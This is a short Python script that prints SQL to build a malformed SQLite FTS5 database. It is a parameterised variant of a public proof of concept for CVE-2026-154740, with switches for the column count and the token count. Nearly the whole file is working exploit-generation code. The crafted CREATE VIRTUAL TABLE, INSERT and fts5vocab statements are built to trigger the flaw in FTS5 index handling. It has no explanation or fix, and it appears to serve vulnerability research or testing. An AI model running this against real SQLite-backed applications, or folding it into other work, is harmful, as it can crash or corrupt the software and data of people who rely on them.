#!/usr/bin/env python3
"""Parameterised generator derived from q7_prefix_gen.py (CVE-2026-154740).

Prints the SQL that builds a q7-like malformed FTS5 database. Parameters:
  --ncols N       number of columns (default 216, as in the public PoC)
  --last-tokens T number of 'ab ' tokens in the rowid=1000000 document
                  (default 270, as in the public PoC)

The public PoC corresponds to --ncols 216 --last-tokens 270.
"""
import argparse

ap = argparse.ArgumentParser()
ap.add_argument("--ncols", type=int, default=216)
ap.add_argument("--last-tokens", type=int, default=270)
args = ap.parse_args()

n = args.ncols
cols = ",".join(f"c{i}" for i in range(n))
rows = ",".join(f"({5 + i * (i + 1) // 2},'ab')" for i in range(n))
extra = ",".join(
    "CASE WHEN dr.i=2 AND vv.term='aa' THEN "
    "replace(hex(zeroblob(126)),'00','x ')||"
    f"replace(hex(zeroblob({64 + (i == n - 1)})),'00','aa ') END"
    for i in range(1, n)
)
print(f"""
CREATE VIRTUAL TABLE ft USING fts5({cols},pad,last,content='');
INSERT INTO ft(rowid,c0) VALUES(3,'aa'),(4,'zz');
INSERT INTO ft(rowid,last) VALUES {rows};
INSERT INTO ft(rowid,c0) VALUES(1000000,replace(hex(zeroblob({args.last_tokens})),'00','ab '));
CREATE VIRTUAL TABLE vv USING fts5vocab(ft,instance);
CREATE TABLE dr(i INTEGER PRIMARY KEY,low TEXT);
INSERT INTO dr VALUES(1,'zz'),(2,'a');
BEGIN;
INSERT INTO ft(rowid,ft,{cols})
SELECT CASE WHEN dr.i=1 THEN 2 ELSE 3 END,
       CASE WHEN dr.i=2 AND vv.term='a0' THEN 'delete' END,
       CASE WHEN dr.i=1 THEN 'a0 aa' WHEN vv.term='a0' THEN 'aa'
            ELSE 'aa '||replace(hex(zeroblob(125)),'00','x ')||
                 'aa '||replace(hex(zeroblob(63)),'00','aa ') END,
       {extra}
FROM dr CROSS JOIN vv WHERE vv.term>=dr.low LIMIT 3;
COMMIT;
""")
